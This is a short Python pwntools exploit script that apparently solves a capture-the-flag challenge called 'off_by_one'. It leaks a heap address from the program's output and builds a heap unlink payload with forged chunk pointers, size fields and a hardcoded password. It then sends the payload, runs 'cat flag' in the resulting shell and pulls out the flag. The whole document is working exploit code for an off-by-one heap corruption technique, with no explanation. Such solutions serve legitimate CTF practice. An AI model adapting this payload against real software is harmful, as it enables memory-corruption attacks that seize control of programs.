from pwn import *
import re

elf = ELF('./off_by_one')
io = process('./off_by_one')

# address of password
pass_addr = elf.symbols['pass']

# get heap leak from output
io.recvuntil(b"@ ")
leak = io.recvuntil(b" ?").strip().decode()
addr = int(leak.replace(" ?", "").strip(), 16)

# calculate pointers for unlink swap
target_ptr = addr + 0x50 + 0x1c
fd = target_ptr - 12
bk = addr + 8


payload = p32(fd) # target
payload += p32(bk) # password address
payload += b"25082\x00" # password for strcmp
payload = payload.ljust(32, b"B") # padding
payload += p32(40) # size of previous chunk
payload += p32(0x28) # makes the allocator think previous chunk is free

io.sendline(payload)

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag.decode())
